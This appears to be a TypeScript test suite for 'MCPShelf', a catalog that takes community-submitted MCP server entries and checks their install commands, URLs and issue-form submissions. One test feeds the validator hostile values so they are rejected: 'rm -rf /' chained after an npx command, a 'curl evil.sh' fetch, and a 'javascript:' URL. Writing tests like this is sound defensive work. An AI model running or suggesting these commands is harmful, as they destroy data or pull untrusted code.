import { describe, it } from 'node:test';
import assert from 'node:assert';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Ajv2020 } from 'ajv/dist/2020.js';
import { fullFormats } from 'ajv-formats/dist/formats.js';
import {
  type CommunityDropinInput,
  loadMergedCatalog,
  normalizeCommunityDropin,
  parseInstallCommand,
  validateCommunityDropin,
} from '../scripts/community-dropins.js';
import { processSubmissionData } from '../scripts/process-submission.js';
import { generateSubmitHtml } from '../scripts/build-site.js';

describe('🌱 MCPShelf Low-Friction Community Drop-In & Issue Funnel Suite', () => {
  it('validates the npx, uvx and Docker recipes in the community README', () => {
    const readme = fs.readFileSync('data/community/README.md', 'utf8');
    const schema = JSON.parse(fs.readFileSync('schemas/community-submission.schema.json', 'utf8'));
    const ajv = new Ajv2020({ allErrors: true, formats: fullFormats });
    const validate = ajv.compile<CommunityDropinInput>(schema);

    const runtimes = [];
    for (const [, json] of readme.matchAll(/^```json\r?\n([\s\S]*?)^```\s*$/gm)) {
      const entry = JSON.parse(json);
      assert.ok(validate(entry), ajv.errorsText(validate.errors));
      assert.deepStrictEqual(validateCommunityDropin(entry, 'data/community/README.md'), []);
      const command = parseInstallCommand(entry.installCommand);
      assert.ok(command?.packageIdentifier, entry.installCommand);
      runtimes.push(command.runtimeCmd);
    }
    assert.deepStrictEqual(runtimes.sort(), ['docker', 'npx', 'uvx']);
  });

  it('validates minimal 5-line JSON drop-ins without requiring serverJson', () => {
    const validEntry = {
      id: 'io.github.example/tiny-mcp',
      title: 'Tiny MCP Utility',
      description: 'Lightweight zero-config MCP utility exposing search and summarize tools.',
      repositoryUrl: 'https://github.com/example/tiny-mcp',
      category: 'developer-tools',
      installCommand: 'uvx tiny-mcp-server',
    };

    const errs = validateCommunityDropin(validEntry, 'data/community/tiny-mcp.json');
    assert.deepStrictEqual(errs, []);

    const normalized = normalizeCommunityDropin(validEntry);
    assert.strictEqual(normalized.id, 'io.github.example/tiny-mcp');
    assert.strictEqual(normalized.runtime, 'uvx');
    assert.strictEqual(normalized.packageIdentifier, 'tiny-mcp-server');
    assert.strictEqual(normalized.installSnippets.terminal, 'uvx tiny-mcp-server');
    assert.ok(normalized.trustScore >= 7.0);
  });

  it('rejects unsafe shell metacharacters in installCommand and invalid URLs', () => {
    const parsedBad = parseInstallCommand('npx -y pkg && rm -rf /');
    assert.strictEqual(parsedBad, null);

    const errs = validateCommunityDropin(
      {
        id: 'io.github.example/bad',
        title: 'Bad',
        description: 'Provides MCP tools for testing sanitization.',
        repositoryUrl: 'javascript:alert(1)',
        category: 'security',
        installCommand: 'npx -y bad; curl evil.sh',
      },
      'data/community/bad.json',
    );
    assert.ok(errs.some((e) => e.includes('repositoryUrl')));
    assert.ok(errs.some((e) => e.includes('metacharacters')));
  });

  it('merges temporary data/community/*.json drop-ins with base catalog cleanly', () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcpshelf-dropin-'));
    try {
      fs.mkdirSync(path.join(tmpDir, 'community'), { recursive: true });
      fs.writeFileSync(
        path.join(tmpDir, 'catalog.json'),
        JSON.stringify([{ id: 'io.github.base/server', title: 'Base Server', description: 'Base registry server entry.' }]),
      );
      fs.writeFileSync(
        path.join(tmpDir, 'community', 'community-demo.json'),
        JSON.stringify({
          id: 'io.github.demo/community-server',
          title: 'Community Demo MCP',
          description: 'Added via a 5-line drop-in JSON pull request cleanly.',
          repositoryUrl: 'https://github.com/demo/community-server',
          category: 'ai-agents',
          installCommand: 'npx -y @demo/community-server',
        }),
      );

      const merged = loadMergedCatalog(tmpDir);
      assert.strictEqual(merged.length, 2);
      const demo = merged.find((s) => s.id === 'io.github.demo/community-server');
      assert.ok(demo);
      assert.strictEqual(demo.installSnippets.terminal, 'npx -y @demo/community-server');
      assert.strictEqual(demo.communityDropin, true);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('processes optional install_command issue submission in --dropin mode without requiring server_json', () => {
    const submissionsPath = path.resolve(process.cwd(), 'data', 'submissions.json');
    const subsBefore = fs.existsSync(submissionsPath) ? fs.readFileSync(submissionsPath, 'utf8') : null;
    let createdDropin: string | undefined;

    try {
      const issueBody = `
### Server Identifier / Package Name
io.github.test-dropin/quick-mcp

### Human-Readable Title
Quick Drop-In MCP Server

### Detailed Description
Installs in one command and provides schema lookup tools without requiring server.json.

### Category
Developer Tools & Utilities

### Source Code Repository URL
https://github.com/test-dropin/quick-mcp

### Install Command (optional — npx / uvx / docker)
uvx quick-mcp
      `.trim();

      const { server, slug, dropinPath } = processSubmissionData(issueBody, { dropinOnly: true });
      createdDropin = dropinPath;

      assert.ok(dropinPath && fs.existsSync(dropinPath));
      assert.strictEqual(slug, 'io-github-test-dropin-quick-mcp');
      assert.strictEqual(server.packageIdentifier, 'quick-mcp');
      assert.strictEqual(server.installSnippets.terminal, 'uvx quick-mcp');

      const dropinJson = JSON.parse(fs.readFileSync(dropinPath, 'utf8'));
      assert.strictEqual(dropinJson.installCommand, 'uvx quick-mcp');
      assert.strictEqual(dropinJson.serverJson, undefined);
    } finally {
      if (createdDropin && fs.existsSync(createdDropin)) {
        fs.unlinkSync(createdDropin);
      }
      if (subsBefore !== null) {
        fs.writeFileSync(submissionsPath, subsBefore, 'utf8');
      }
    }
  });

  it('includes optional install_command in generated submit.html form & GitHub issue prefill', () => {
    const html = generateSubmitHtml([{ id: 'developer-tools', name: 'Developer Tools', icon: '⚡', description: 'Tools' }]);
    assert.ok(html.includes('id="server-install"'));
    assert.ok(html.includes("params.set('install_command'"));
  });
});
